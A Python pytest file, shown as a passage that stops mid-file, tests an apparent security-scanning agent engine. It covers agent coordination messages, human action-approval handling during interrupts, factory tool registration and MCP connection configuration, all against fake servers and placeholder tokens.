"""AI Agent step 9: engine graph, MCP registration and sessions.

Consolidated and re-verified against the current implementation.
Legacy sources:
- tests/test_58_engine_graph_mcp_registration_session.py
"""

from __future__ import annotations

import os
import sys
from collections.abc import Iterator
from pathlib import Path

import pytest

pytest.importorskip("agents")

_SRC = Path(__file__).resolve().parents[1] / "src"
for _entry in (str(_SRC), str(_SRC / "riftavyr_evolution" / "python")):
    if _entry not in sys.path:
        sys.path.insert(0, _entry)

from security_analyzer.core import env_loader  # noqa: E402

_SCRUB_PREFIXES = ("RIFTAVYR_", "ACTION_APPROVAL_", "DEDUPE_LLM_", "SECURITY_ANALYZER_")
_SCRUB_SUFFIXES = ("_API_KEY", "_API_BASE")


@pytest.fixture(autouse=True)
def _hermetic_environment() -> Iterator[None]:
    """Scrub RIFTAVYR/provider variables and block fallback .env discovery for every test."""
    saved = dict(os.environ)
    original_fallback_env_files = env_loader._fallback_env_files
    env_loader._fallback_env_files = lambda: []
    for key in list(os.environ):
        if key.startswith(_SCRUB_PREFIXES) or key.endswith(_SCRUB_SUFFIXES):
            del os.environ[key]
    try:
        yield
    finally:
        os.environ.clear()
        os.environ.update(saved)
        env_loader._fallback_env_files = original_fallback_env_files



@pytest.fixture(autouse=True)
def _isolate_mcp_config(monkeypatch, tmp_path_factory, _hermetic_environment) -> None:
    """Keep tests from connecting to a developer's configured MCP servers."""
    missing = tmp_path_factory.mktemp("mcp-isolation") / "no-servers.json"
    monkeypatch.setenv("RIFTAVYR_AGENT_MCP_CONFIG", str(missing))
    monkeypatch.delenv("RIFTAVYR_AGENT_MCP_ONLY", raising=False)
    monkeypatch.delenv("RIFTAVYR_AGENT_MCP_EXCLUDE", raising=False)


@pytest.fixture(autouse=True)
def _plain_terminal(monkeypatch, _hermetic_environment) -> None:
    """Make rich terminal output deterministic in tests."""
    monkeypatch.setenv("TERM", "dumb")
    for name in ("COLORTERM", "FORCE_COLOR", "NO_COLOR", "TTY_COMPATIBLE"):
        monkeypatch.delenv(name, raising=False)


@pytest.fixture(autouse=True)
def _isolate_approval_history(monkeypatch, tmp_path_factory, _hermetic_environment) -> None:
    """Keep approval history out of the developer's home directory."""
    from security_analyzer.agent_engine.interface.tui import approval_history

    monkeypatch.setattr(approval_history, "HISTORY_DIR", tmp_path_factory.mktemp("approval-history"))





# ============================================================================
# Merged from legacy tests/test_58_engine_graph_mcp_registration_session.py
# ============================================================================
# ==========================================================================
# Source section 1/2: test_engine_graph_mcp_registration_session.py
# ==========================================================================
# ============================================================================
# merged from test_agent_graph_coordination__approval_message_interrupts.py
# ============================================================================
# ============================================================================
# merged from test_agent_graph_coordination.py
# ============================================================================
"""Tests for parent/child coordination once a non-interactive child has finished.

A non-interactive agent's loop returns after its terminal state, so nothing will
ever read a message sent to it afterwards. Messaging it must say so instead of
reporting delivery, waiting on it must return at once, and its completion report
must carry the ids of the reports it actually filed so the parent does not have
to go asking.
"""


import json  # noqa: E402
from typing import TYPE_CHECKING, Any, cast  # noqa: E402

import pytest  # noqa: E402
from agents.tool_context import ToolContext  # noqa: E402
from security_analyzer.agent_engine.core.agents import AgentCoordinator  # noqa: E402
from security_analyzer.agent_engine.tools.agents_graph.tools import agent_finish, send_message_to_agent, wait_for_agents  # noqa: E402

from security_analyzer.agent_engine.report.state import ReportState, set_global_report_state  # noqa: E402

if TYPE_CHECKING:
    from collections.abc import Iterator
    from pathlib import Path


@pytest.fixture
def report_state(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Iterator[ReportState]:
    monkeypatch.chdir(tmp_path)
    state = ReportState(run_name="test-run")
    set_global_report_state(state)
    yield state
    set_global_report_state(None)


async def _graph(*, interactive: bool) -> AgentCoordinator:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child", "Validator", parent_id="root")
    await coordinator.attach_runtime("root", resumable=interactive)
    await coordinator.attach_runtime("child", resumable=interactive)
    return coordinator


async def _call(
    tool: Any, coordinator: AgentCoordinator, agent_id: str, args: dict[str, Any], **extra: Any
) -> dict[str, Any]:
    ctx = ToolContext(
        context={"coordinator": coordinator, "agent_id": agent_id, **extra},
        tool_name=tool.name,
        tool_call_id="call-1",
        tool_arguments="{}",
    )
    raw: str = await tool.on_invoke_tool(ctx, json.dumps(args))
    return cast("dict[str, Any]", json.loads(raw))


# --- send_message_to_agent -------------------------------------------------------


@pytest.mark.asyncio
async def test_message_to_finished_non_interactive_child_is_not_delivered() -> None:
    coordinator = await _graph(interactive=False)
    await coordinator.set_status("child", "completed")

    result = await _call(
        send_message_to_agent,
        coordinator,
        "root",
        {"target_agent_id": "child", "message": "did you file it?", "message_type": "query"},
    )

    assert result["success"] is False
    assert result["delivery_status"] == "not_delivered"
    assert result["target_status"] == "completed"
    assert "list_reports" in result["error"]
    assert coordinator.pending_counts.get("child", 0) == 0
    assert coordinator.runtimes["child"].mailbox == []


@pytest.mark.asyncio
@pytest.mark.parametrize("status", ["stopped", "failed", "crashed"])
async def test_every_terminal_non_interactive_status_is_unreachable(status: str) -> None:
    coordinator = await _graph(interactive=False)
    await coordinator.set_status("child", status)

    assert await coordinator.send("child", {"from": "root", "content": "hi"}) is False
    assert await coordinator.reachability("child") == (False, status)


@pytest.mark.asyncio
@pytest.mark.parametrize("status", ["running", "waiting"])
async def test_message_to_live_child_is_delivered(status: str) -> None:
    coordinator = await _graph(interactive=False)
    await coordinator.set_status("child", status)

    result = await _call(
        send_message_to_agent,
        coordinator,
        "root",
        {"target_agent_id": "child", "message": "wrap up"},
    )

    assert result["success"] is True
    assert result["delivery_status"] == "delivered"
    assert coordinator.pending_counts["child"] == 1


@pytest.mark.asyncio
async def test_message_to_finished_interactive_child_still_wakes_it() -> None:
    # An interactive loop parks after finishing and resumes on a message.
    coordinator = await _graph(interactive=True)
    await coordinator.set_status("child", "completed")

    result = await _call(
        send_message_to_agent,
        coordinator,
        "root",
        {"target_agent_id": "child", "message": "one more thing"},
    )

    assert result["success"] is True
    assert coordinator.pending_counts["child"] == 1


@pytest.mark.asyncio
async def test_unknown_target_is_reported_as_not_found() -> None:
    coordinator = await _graph(interactive=False)

    result = await _call(
        send_message_to_agent,
        coordinator,
        "root",
        {"target_agent_id": "ghost", "message": "hello"},
    )

    assert result["success"] is False
    assert result["target_status"] is None
    assert "not found" in result["error"]


# --- wait_for_agents -------------------------------------------------------------


@pytest.mark.asyncio
async def test_wait_returns_at_once_when_no_child_can_answer() -> None:
    coordinator = await _graph(interactive=False)
    await coordinator.set_status("child", "completed")
    # The completion report was already consumed in an earlier turn.

    result = await _call(
        wait_for_agents,
        coordinator,
        "root",
        {"reason": "waiting for validator", "timeout_seconds": 240},
    )

    assert result["wait_outcome"] == "no_active_agents"
    assert result["agents"] == [{"agent_id": "child", "name": "Validator", "status": "completed"}]
    assert coordinator.statuses["root"] == "running"


@pytest.mark.asyncio
async def test_wait_delivers_a_pending_report_before_checking_liveness() -> None:
    coordinator = await _graph(interactive=False)
    await coordinator.send("root", {"from": "child", "type": "completion", "content": "done"})
    await coordinator.set_status("child", "completed")

    result = await _call(wait_for_agents, coordinator, "root", {"timeout_seconds": 5})

    assert result["wait_outcome"] == "message_arrived"
    assert result["pending_messages"] == 1


@pytest.mark.asyncio
async def test_wait_still_parks_while_a_child_is_running() -> None:
    coordinator = await _graph(interactive=False)

    result = await _call(wait_for_agents, coordinator, "root", {"timeout_seconds": 1})

    assert result["wait_outcome"] == "timeout"


@pytest.mark.asyncio
async def test_interactive_wait_parks_even_without_active_children() -> None:
    # In an interactive run a finished child can be woken later, so parking is
    # legitimate; the run loop's own auto-resume bounds the wait.
    coordinator = await _graph(interactive=True)
    await coordinator.set_status("child", "completed")

    result = await _call(
        wait_for_agents, coordinator, "root", {"timeout_seconds": 5}, interactive=True
    )

    assert result["wait_outcome"] == "waiting"


# --- agent_finish ----------------------------------------------------------------


@pytest.mark.asyncio
async def test_agent_finish_lists_the_reports_the_child_filed(report_state: ReportState) -> None:
    coordinator = await _graph(interactive=False)
    mine = report_state.add_vulnerability_report(
        title="IDOR on /api/audits", severity="high", agent_id="child", agent_name="Validator"
    )
    report_state.add_vulnerability_report(title="Root's own", severity="low", agent_id="root")

    result = await _call(
        agent_finish,
        coordinator,
        "child",
        {"result_summary": "confirmed", "findings": ["IDOR confirmed"]},
        parent_id="root",
    )

    assert result["filed_report_ids"] == [mine]
    delivered = coordinator.runtimes["root"].mailbox
    assert len(delivered) == 1
    assert delivered[0]["filed_report_ids"] == [mine]
    body = delivered[0]["content"]
    assert f"- {mine} [HIGH] IDOR on /api/audits" in body
    assert "Root's own" not in body


@pytest.mark.asyncio
async def test_agent_finish_states_explicitly_when_nothing_was_filed(
    report_state: ReportState,
) -> None:
    coordinator = await _graph(interactive=False)
    report_state.add_vulnerability_report(title="Someone else's", severity="low", agent_id="root")

    result = await _call(
        agent_finish,
        coordinator,
        "child",
        {"result_summary": "nothing exploitable", "findings": ["ruled out X"]},
        parent_id="root",
    )

    assert result["filed_report_ids"] == []
    body = coordinator.runtimes["root"].mailbox[0]["content"]
    assert "Vulnerability reports filed by this agent" in body
    assert body.index("filed by this agent") < body.index("- (none)")


@pytest.mark.asyncio
async def test_agent_finish_without_report_state_still_completes() -> None:
    set_global_report_state(None)
    coordinator = await _graph(interactive=False)

    result = await _call(
        agent_finish, coordinator, "child", {"result_summary": "done"}, parent_id="root"
    )

    assert result["success"] is True
    assert result["filed_report_ids"] == []


# ============================================================================
# merged from test_approval_message_interrupts.py
# ============================================================================
"""Message interruptions preserve pending approval results and queued reports."""


import asyncio  # noqa: E402
from unittest.mock import AsyncMock, MagicMock  # noqa: E402

from agents import Agent, RunConfig  # noqa: E402
from agents.memory import SQLiteSession  # noqa: E402
from agents.models.interface import Model  # noqa: E402
from agents.tool import FunctionTool  # noqa: E402
from openai.types.responses import (  # noqa: E402
    Response,
    ResponseCompletedEvent,
    ResponseFunctionToolCall,
    ResponseOutputMessage,
    ResponseOutputText,
)
from security_analyzer.agent_engine.config.settings import ActionApprovalSettings  # noqa: E402
from security_analyzer.agent_engine.core.action_approvals import ActionApprovalGuard, guard_function_tool  # noqa: E402

from security_analyzer.agent_engine.core import execution  # noqa: E402

if TYPE_CHECKING:
    from collections.abc import AsyncIterator


async def _complete_child(coordinator: AgentCoordinator) -> None:
    ctx = ToolContext(
        context={"coordinator": coordinator, "agent_id": "child", "parent_id": "root"},
        tool_name="agent_finish",
        tool_call_id="complete",
        tool_arguments="{}",
    )
    await agent_finish.on_invoke_tool(
        ctx, json.dumps({"result_summary": "done", "report_to_parent": True})
    )


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "pending_agent,interrupt,interactive,expected",
    [
        (None, True, True, "immediate"),
        ("child", True, True, "immediate"),
        ("root", True, True, "after_turn"),
        ("root", False, True, None),
        ("root", True, False, None),
    ],
)
async def test_send_interrupts_only_defer_for_the_targets_pending_approval(
    pending_agent: str | None, interrupt: bool, interactive: bool, expected: str | None
) -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "Parent", parent_id=None)
    guard = MagicMock(spec=ActionApprovalGuard)
    guard.pending.return_value = [] if pending_agent is None else [{"agent_id": pending_agent}]
    coordinator.action_approvals = guard
    stream = MagicMock()
    await coordinator.attach_runtime("root", interrupt_on_message=interactive)
    await coordinator.attach_stream("root", stream)

    assert await coordinator.send(
        "root", {"from": "child", "type": "completion", "content": "done"}, interrupt=interrupt
    )

    if expected is None:
        stream.cancel.assert_not_called()
    else:
        stream.cancel.assert_called_once_with(mode=expected)
    assert coordinator.pending_counts["root"] == 1
    assert coordinator.statuses["root"] == "running"


@pytest.mark.asyncio
@pytest.mark.parametrize("decision", ["timed_out", "approved", "denied"])
async def test_child_completion_preserves_pending_approval_result_and_processes_message(  # noqa: PLR0915
    tmp_path: Any, decision: str, monkeypatch: pytest.MonkeyPatch
) -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "Parent", parent_id=None)
    await coordinator.register("child", "Observer", parent_id="root")
    events: list[dict[str, Any]] = []
    guard = ActionApprovalGuard(
        ActionApprovalSettings.model_validate(
            {"enabled": True, "mode": "ask", "timeout_seconds": 0.2}
        ),
        event_sink=events.append,
    )
    monkeypatch.setattr(
        guard, "_evaluate", AsyncMock(return_value=(0.9, "deletes_data", "Deletes a fixture row"))
    )
    coordinator.action_approvals = guard
    execute = AsyncMock(return_value="Executed fixture action")
    tool = guard_function_tool(
        FunctionTool(
            name="exec_command",
            description="Fixture action",
            params_json_schema={"type": "object", "properties": {}, "additionalProperties": False},
            on_invoke_tool=execute,
        )
    )
    outputs: list[ResponseFunctionToolCall | ResponseOutputMessage] = [
        ResponseFunctionToolCall(
            type="function_call", name="exec_command", call_id="action", arguments="{}"
        ),
        ResponseFunctionToolCall(
            type="function_call", name="wait_for_agents", call_id="wait", arguments="{}"
        ),
        ResponseOutputMessage(
            id="message",
            type="message",
            role="assistant",
            status="completed",
            content=[
                ResponseOutputText(type="output_text", text="Continuing work", annotations=[])
            ],
        ),
    ]
    model_inputs: list[Any] = []

    async def stream_response(*args: Any, **_kwargs: Any) -> AsyncIterator[ResponseCompletedEvent]:
        model_inputs.append(args[1])
        response = Response(
            id=f"response-{len(model_inputs)}",
            created_at=0,
            model="fixture",
            object="response",
            output=[outputs.pop(0)],
            parallel_tool_calls=False,
            tool_choice="auto",
            tools=[],
        )
        yield ResponseCompletedEvent(
            type="response.completed", response=response, sequence_number=1
        )

    model = MagicMock(spec=Model)
    model.stream_response = stream_response
    agent = Agent(name="Parent", model=model, tools=[tool, wait_for_agents])
    session = SQLiteSession("root", tmp_path / "agents.db")
    await coordinator.attach_runtime("root", session=session, interrupt_on_message=True)

    async def run_cycle(input_data: Any) -> Any:
        return await execution._run_cycle(
            agent,
            coordinator,
            "root",
            input_data=input_data,
            run_config=RunConfig(tracing_disabled=True),
            context={"coordinator": coordinator, "agent_id": "root", "interactive": True},
            max_turns=5,
            session=session,
            interactive=True,
            event_sink=None,
            hooks=None,
        )

    task = asyncio.create_task(
        run_cycle("Perform the fixture action, then read the observer report")
    )
    try:
        async with asyncio.timeout(5):
            while not guard.pending():
                await asyncio.sleep(0)
        approval_id = guard.pending()[0]["approval_id"]
        await _complete_child(coordinator)
        assert not task.done()
        assert guard.pending()[0]["approval_id"] == approval_id
        assert coordinator.statuses["root"] == "running"
        if decision != "timed_out":
            assert guard.resolve(approval_id, approved=decision == "approved")
        await asyncio.wait_for(task, timeout=5)

        assert [e["decision"] for e in events if e["type"] == "resolved"] == [decision]
        assert coordinator.statuses["root"] == "running"
        assert coordinator.pending_counts["root"] == 1
        stored = cast("list[dict[str, Any]]", await session.get_items())
        action_result = next(item for item in stored if item.get("type") == "function_call_output")
        assert action_result["call_id"] == "action"
        if decision == "approved":
            assert action_result["output"] == "Executed fixture action"
            execute.assert_awaited_once()
        else:
            assert ("no answer within" if decision == "timed_out" else "denied by a person") in str(
                action_result["output"]
            )
            assert "agent or scan stopped" not in str(action_result["output"])
            execute.assert_not_awaited()

        await run_cycle([])

        assert coordinator.pending_counts["root"] == 0
        assert coordinator.statuses["root"] == "running"
        stored = cast("list[dict[str, Any]]", await session.get_items())
        report_index = next(
            i
            for i, item in enumerate(stored)
            if item.get("role") == "user" and "Observer" in str(item.get("content"))
        )
        assert stored.index(action_result) < report_index
        assert "Observer" in str(model_inputs[-1])
        assert "message_arrived" in str(model_inputs[-1])
        assert not outputs
    finally:
        if not task.done():
            task.cancel()
        await asyncio.gather(task, return_exceptions=True)
        session.close()


# ============================================================================
# merged from test_agent_tool_registration__mcp_client.py
# ============================================================================
import pytest as _merge_pytest  # noqa: E402

# ============================================================================
# merged from test_agent_tool_registration.py
# ============================================================================
"""Tests for scan-agent tool registration in factory."""


from typing import TYPE_CHECKING  # noqa: E402

import pytest  # noqa: E402

from ai_agent.engine.agent_engine.agents import factory  # noqa: E402

if TYPE_CHECKING:
    from agents.tool_context import ToolContext


def _tool(name: str) -> FunctionTool:
    # A per-tool closure keeps two same-named tools unequal, which is what the
    # duplicate-name tests exercise.
    async def invoke(_ctx: ToolContext[Any], _input: str) -> str:
        return "ok"

    return FunctionTool(
        name=name,
        description="test tool",
        params_json_schema={"type": "object", "properties": {}, "additionalProperties": False},
        on_invoke_tool=invoke,
    )


@pytest.fixture(autouse=False)
def _reset_registry() -> object:
    saved = list(factory._EXTRA_TOOLS)
    factory._EXTRA_TOOLS.clear()
    try:
        yield
    finally:
        factory._EXTRA_TOOLS[:] = saved


@_merge_pytest.mark.usefixtures('_reset_registry')
def test_register_agent_tools_is_deduped() -> None:
    tool = _tool("dup")
    factory.register_agent_tools(tool)
    factory.register_agent_tools(tool)
    assert factory.registered_agent_tools() == (tool,)


@_merge_pytest.mark.usefixtures('_reset_registry')
def test_registered_tools_appear_before_lifecycle_tool() -> None:
    tool = _tool("extra")
    factory.register_agent_tools(tool)

    root = factory.build_riftavyr_agent_agent(is_root=True)
    child = factory.build_riftavyr_agent_agent(is_root=False)

    root_names = [t.name for t in root.tools]
    child_names = [t.name for t in child.tools]

    assert root_names[-2:] == ["extra", "finish_scan"]
    assert child_names[-2:] == ["extra", "agent_finish"]


@_merge_pytest.mark.usefixtures('_reset_registry')
def test_root_ends_with_the_given_finish_tool() -> None:
    root = factory.build_riftavyr_agent_agent(is_root=True, finish_tool=_tool("finish_pr_review"))

    root_names = [t.name for t in root.tools]

    assert root_names[-1] == "finish_pr_review"
    assert "finish_scan" not in root_names


@_merge_pytest.mark.usefixtures('_reset_registry')
def test_per_call_extra_tools_stack_with_registry() -> None:
    factory.register_agent_tools(_tool("registered"))

    agent = factory.build_riftavyr_agent_agent(is_root=True, extra_tools=[_tool("per_call")])
    names = [t.name for t in agent.tools]

    assert "registered" in names
    assert "per_call" in names
    assert names[-1] == "finish_scan"


@_merge_pytest.mark.usefixtures('_reset_registry')
def test_register_agent_tools_rejects_duplicate_names() -> None:
    factory.register_agent_tools(_tool("same_name"))

    with pytest.raises(ValueError, match="same_name"):
        factory.register_agent_tools(_tool("same_name"))


@_merge_pytest.mark.usefixtures('_reset_registry')
def test_per_call_extra_tools_reject_duplicate_registered_names() -> None:
    factory.register_agent_tools(_tool("same_name"))

    with pytest.raises(ValueError, match="same_name"):
        factory.build_riftavyr_agent_agent(is_root=True, extra_tools=[_tool("same_name")])


@_merge_pytest.mark.usefixtures('_reset_registry')
def test_report_tool_replaces_create_vulnerability_report() -> None:
    for is_root in (True, False):
        agent = factory.build_riftavyr_agent_agent(is_root=is_root, report_tool=_tool("file_pr_finding"))
        names = [t.name for t in agent.tools]
        assert "file_pr_finding" in names
        assert "create_vulnerability_report" not in names
        assert isinstance(agent.instructions, str)
        assert "file_pr_finding" in agent.instructions
        assert "create_vulnerability_report" not in agent.instructions


def _descriptions(tools: list[Any]) -> list[str]:
    return [t.description for t in tools if isinstance(t, FunctionTool)]


@_merge_pytest.mark.usefixtures('_reset_registry')
def test_coverage_tools_can_be_turned_off() -> None:
    coverage = {"record_coverage", "update_coverage", "list_coverage"}
    for is_root in (True, False):
        on = factory.build_riftavyr_agent_agent(is_root=is_root, is_whitebox=True)
        off = factory.build_riftavyr_agent_agent(is_root=is_root, is_whitebox=True, coverage_tools=False)
        assert coverage <= {t.name for t in on.tools}
        assert not coverage & {t.name for t in off.tools}
        assert isinstance(on.instructions, str)
        assert isinstance(off.instructions, str)
        assert "- COVERAGE" in on.instructions
        assert "## Recording Closure" in on.instructions
        assert not any(name in off.instructions for name in coverage)
        on_descriptions = "\n".join(_descriptions(on.tools))
        off_descriptions = "\n".join(_descriptions(off.tools))
        if is_root:
            assert "Coverage reconciliation" in on_descriptions
            assert "Coverage reconciliation" not in off_descriptions
        assert not any(name in off_descriptions for name in coverage)

    diff_on = factory.build_riftavyr_agent_agent(is_root=True, is_diff_scoped=True)
    diff_off = factory.build_riftavyr_agent_agent(is_root=True, is_diff_scoped=True, coverage_tools=False)
    assert isinstance(diff_on.instructions, str)
    assert isinstance(diff_off.instructions, str)
    assert "Record coverage per changed component" in diff_on.instructions
    assert "`needs_follow_up` coverage" in diff_on.instructions
    assert "Record coverage per changed component" not in diff_off.instructions
    assert "`needs_follow_up` coverage" not in diff_off.instructions
    assert not any(name in diff_off.instructions for name in coverage)


@_merge_pytest.mark.usefixtures('_reset_registry')
def test_instructions_override_is_used_verbatim() -> None:
    custom = "You are a scan agent. Follow the provided scope."

    agent = factory.build_riftavyr_agent_agent(is_root=True, instructions_override=custom)

    assert agent.instructions == custom


@_merge_pytest.mark.usefixtures('_reset_registry')
def test_no_override_renders_builtin_prompt() -> None:
    agent = factory.build_riftavyr_agent_agent(is_root=True)

    assert isinstance(agent.instructions, str)
    assert agent.instructions != ""


@_merge_pytest.mark.usefixtures('_reset_registry')
def test_wait_for_user_is_interactive_only() -> None:
    """Yielding to the user is meaningless when no user is attached."""
    interactive = factory.build_riftavyr_agent_agent(is_root=True, interactive=True)
    autonomous = factory.build_riftavyr_agent_agent(is_root=True, interactive=False)

    assert "wait_for_user" in [t.name for t in interactive.tools]
    assert "wait_for_user" not in [t.name for t in autonomous.tools]


@_merge_pytest.mark.usefixtures('_reset_registry')
def test_wait_for_agents_is_available_in_both_modes() -> None:
    for interactive in (True, False):
        agent = factory.build_riftavyr_agent_agent(is_root=True, interactive=interactive)
        assert "wait_for_agents" in [t.name for t in agent.tools]


@_merge_pytest.mark.usefixtures('_reset_registry')
def test_strict_tool_schemas_can_be_disabled_per_route() -> None:
    """Claude routes cap strict tools; the toolset must be sendable without strict."""
    agent = factory.build_riftavyr_agent_agent(is_root=True, strict_tool_schemas=False)

    function_tools = [t for t in agent.tools if isinstance(t, FunctionTool)]
    assert function_tools
    assert not any(t.strict_json_schema for t in function_tools)


@_merge_pytest.mark.usefixtures('_reset_registry')
def test_disabling_strict_leaves_shared_tools_untouched() -> None:
    factory.build_riftavyr_agent_agent(is_root=True, strict_tool_schemas=False)
    agent = factory.build_riftavyr_agent_agent(is_root=True)

    assert any(t.strict_json_schema for t in agent.tools if isinstance(t, FunctionTool))


@_merge_pytest.mark.usefixtures('_reset_registry')
@pytest.mark.parametrize(
    ("tool_name", "output", "completed"),
    [
        ("finish_pr_review", '{"success": true, "review_completed": true}', True),
        ("finish_pr_review", '{"success": false, "error": "agents_still_active"}', False),
        ("finish_scan", '{"success": true, "scan_completed": true}', True),
        ("think", '{"success": true, "review_completed": true}', False),
        ("think", '{"success": true, "agent_completed": true}', False),
        ("validator_finish", '{"success": true, "agent_completed": true}', True),
    ],
)
def test_lifecycle_tool_completed(tool_name: str, output: str, completed: bool) -> None:
    assert factory._lifecycle_tool_completed(tool_name, output) is completed


@_merge_pytest.mark.usefixtures('_reset_registry')
def test_select_tools_picks_each_agents_tools() -> None:
    calls: list[tuple[bool, list[str]]] = []

    def select(*, is_root: bool, skills: list[str], tools: list[Any]) -> list[Any]:
        calls.append((is_root, skills))
        return [t for t in tools if t.name in {"think", "agent_finish"}]

    child = factory.make_child_factory(select_tools=select)(name="v", skills=["xss"])
    root = factory.build_riftavyr_agent_agent(is_root=True, select_tools=select)

    assert [t.name for t in child.tools] == ["think", "agent_finish"]
    assert [t.name for t in root.tools] == ["think"]
    assert calls == [(False, ["xss"]), (True, [])]


@_merge_pytest.mark.usefixtures('_reset_registry')
def test_proxy_tools_can_be_turned_off() -> None:
    proxy = {
        "list_requests",
        "view_request",
        "repeat_request",
        "list_sitemap",
        "view_sitemap_entry",
        "scope_rules",
        "search_burp_history",
        "inspect_burp_exchange",
    }
    for is_root in (True, False):
        on = factory.build_riftavyr_agent_agent(is_root=is_root)
        off = factory.build_riftavyr_agent_agent(is_root=is_root, proxy_tools=False)
        assert proxy <= {t.name for t in on.tools}
        assert not proxy & {t.name for t in off.tools}
        assert isinstance(on.instructions, str)
        assert isinstance(off.instructions, str)
        sections = ("PROXY & INTERCEPTION", "BURP PROXY ERROR PAGES", "- HTTP EVIDENCE")
        assert all(section in on.instructions for section in sections)
        assert not any(section in off.instructions for section in sections)
        assert "PROGRAMMING:" in off.instructions


# ============================================================================
# merged from test_mcp_client.py
# ============================================================================
"""Tests for the generic MCP dispatch model.

Connections are connected without being registered as agent tools; their live
sessions go into a per-run registry; and every agent reaches them through the
two dispatch tools ``describe_mcp`` and ``call_mcp``.
"""


import contextlib  # noqa: E402
import re  # noqa: E402
import time  # noqa: E402
from functools import partial  # noqa: E402

from agents.mcp import MCPServer, MCPServerStdio, MCPServerStreamableHttp  # noqa: E402
from agents.tool_context import ToolContext as ToolContext__m2  # noqa: E402
from mcp.types import CallToolResult, ImageContent, TextContent  # noqa: E402
from mcp.types import Tool as MCPTool  # noqa: E402
from pydantic import ValidationError  # noqa: E402
from security_analyzer.agent_engine.agents.prompt import render_system_prompt  # noqa: E402
from security_analyzer.agent_engine.tools.mcp import (  # noqa: E402
    MCP_REGISTRY_CONTEXT_KEY,
    BearerAuth,
    McpCallInfo,
    McpConnectionConfig,
    McpConnectionRequest,
    McpRegistry,
    SupervisedMcpSession,
    attach_mcp_requests,
    call_mcp,
    describe_mcp,
    get_mcp_tool_schema,
    list_mcps,
    load_user_mcp_configs,
    namespaced_tool_name,
    resolve_mcp_call,
    search_mcp_tools,
)
from security_analyzer.agent_engine.tools.mcp import agent_tools as mcp_agent_tools  # noqa: E402
from security_analyzer.agent_engine.tools.mcp import client as mcp_client  # noqa: E402
from security_analyzer.agent_engine.tools.mcp import registry as mcp_registry_mod  # noqa: E402
from security_analyzer.agent_engine.tools.mcp import session as mcp_session_mod  # noqa: E402

from security_analyzer.agent_engine.interface.tui.live_view import TuiLiveView  # noqa: E402

if TYPE_CHECKING:
    from collections.abc import Callable
    from pathlib import Path


class FakeMCPServer(MCPServer):
    """A connected MCP server stand-in, so tests never touch the network."""

    def __init__(self, name: str, tools: list[MCPTool]) -> None:
        super().__init__()
        self._name = name
        self._tools = tools
        self.calls: list[tuple[str, dict[str, Any] | None]] = []

    @property
    def name(self) -> str:
        return self._name

    async def connect(self) -> None:
        return None

    async def cleanup(self) -> None:
        return None

    async def list_tools(
        self,
        run_context: Any = None,
        agent: Any = None,
    ) -> list[MCPTool]:
        return list(self._tools)

    async def call_tool(
        self,
        tool_name: str,
        arguments: dict[str, Any] | None,
        meta: dict[str, Any] | None = None,
    ) -> CallToolResult:
        self.calls.append((tool_name, arguments))
        return CallToolResult(content=[TextContent(type="text", text=f"routed:{tool_name}")])

    async def list_prompts(self) -> Any:
        raise NotImplementedError

    async def get_prompt(self, name: str, arguments: dict[str, Any] | None = None) -> Any:
        raise NotImplementedError


class ErroringMCPServer(FakeMCPServer):
    """A connected server whose calls come back as MCP errors (isError=True)."""

    async def call_tool(
        self,
        tool_name: str,
        arguments: dict[str, Any] | None,
        meta: dict[str, Any] | None = None,
    ) -> CallToolResult:
        self.calls.append((tool_name, arguments))
        return CallToolResult(
            content=[TextContent(type="text", text=f"boom:{tool_name}")],
            isError=True,
        )


class MultiBlockErrorServer(FakeMCPServer):
    """An errored call whose serialized output is a list (multiple content blocks)."""

    async def call_tool(
        self,
        tool_name: str,
        arguments: dict[str, Any] | None,
        meta: dict[str, Any] | None = None,
    ) -> CallToolResult:
        self.calls.append((tool_name, arguments))
        return CallToolResult(
            content=[
                TextContent(type="text", text="first"),
                TextContent(type="text", text="second"),
            ],
            isError=True,
        )


class StructuredErrorServer(FakeMCPServer):
    """An errored call whose serialized output is a string (structured content)."""

    def __init__(self, name: str, tools: list[MCPTool]) -> None:
        super().__init__(name, tools)
        # The base server sets this in __init__, so flip it on the instance to
        # take the structured-content serialization branch.
        self.use_structured_content = True

    async def call_tool(
        self,
        tool_name: str,
        arguments: dict[str, Any] | None,
        meta: dict[str, Any] | None = None,
    ) -> CallToolResult:
        self.calls.append((tool_name, arguments))
        return CallToolResult(
            content=[TextContent(type="text", text="ignored")],
            structuredContent={"error": "boom"},
            isError=True,
        )


def _mcp_tool(name: str, *, description: str | None = None) -> MCPTool:
    return MCPTool(
        name=name,
        description=description if description is not None else f"remote tool {name}",
        inputSchema={"type": "object", "properties": {"path": {"type": "string"}}},
    )


def _config(name: str, allowed_tools: list[str] | None) -> McpConnectionConfig:
    return McpConnectionConfig(
        name=name,
        url="https://mcp.example.com",
        auth=BearerAuth(token="run-token"),  # nosec B106
        allowed_tools=allowed_tools,
    )


def _built_server(server: MCPServer) -> mcp_client.BuiltMcpServer:
    return mcp_client.BuiltMcpServer(server, None)


def _ctx(registry: McpRegistry | None) -> ToolContext__m2[dict[str, Any]]:
    context: dict[str, Any] = {} if registry is None else {MCP_REGISTRY_CONTEXT_KEY: registry}
    return ToolContext__m2(
        context=context,
        tool_name="mcp",
        tool_call_id="call-1",
        tool_arguments="{}",
    )


async def _aclose_all(connections: list[Any]) -> None:
    """Close every supervised session a connect/attach test opened, so no
    supervising task leaks into the event loop's teardown."""
    for connection in connections:
        await connection.session.aclose()


@pytest.fixture(autouse=False)
def _clear_mcp_env(monkeypatch: pytest.MonkeyPatch) -> None:
    """Hide any MCP settings the developer has exported in their own shell."""
    for name in ("RIFTAVYR_AGENT_MCP_CONFIG", "RIFTAVYR_AGENT_MCP_ONLY", "RIFTAVYR_AGENT_MCP_EXCLUDE"):
        monkeypatch.delenv(name, raising=False)


# --- config contract ---------------------------------------------------------


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
def test_bearer_config_parses_from_dict() -> None:
    config = McpConnectionConfig.model_validate(
        {
            "name": "files_main",
            "transport": "http",
            "url": "https://mcp.example.com",
            "auth": {"kind": "bearer", "token": "abc"},
            "allowed_tools": ["list_files"],
        }
    )

    assert isinstance(config.auth, BearerAuth)
    assert config.auth.token == "abc"  # nosec B105
    assert config.allowed_tools == ["list_files"]


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
